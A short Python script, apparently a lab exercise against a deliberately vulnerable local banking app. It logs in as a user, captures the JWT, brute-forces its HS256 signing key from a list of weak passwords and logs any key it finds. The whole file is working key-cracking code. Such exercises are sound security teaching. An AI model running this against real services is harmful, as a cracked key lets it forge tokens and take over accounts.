import jwt
import requests

URL_BASE = "http://127.0.0.1:5000"

CHAVES_CANDIDATAS = ["123", "senha", "secret", "banco", "123456", "broken-bank"]


def login(usuario, senha):
    resposta = requests.post(
        f"{URL_BASE}/login",
        json={"usuario": usuario, "senha": senha},
    )
    return resposta.json().get("token")


def quebrar_chave(token):
    for chave in CHAVES_CANDIDATAS:
        try:
            jwt.decode(token, chave, algorithms=["HS256"])
            return chave
        except jwt.InvalidSignatureError:
            continue
    return None


if __name__ == "__main__":
    token_ana = login("ana", "senha123")
    print(f"Token da Ana capturado: {token_ana}")

    chave_encontrada = quebrar_chave(token_ana)
    if chave_encontrada:
        print(f"Chave de assinatura descoberta: {chave_encontrada}")
        requests.post(f"{URL_BASE}/log", json={
            "tipo": "chave_quebrada",
            "descricao": f"Chave de assinatura descoberta: {chave_encontrada}",
        })
    else:
        print("Nenhuma chave da lista funcionou.")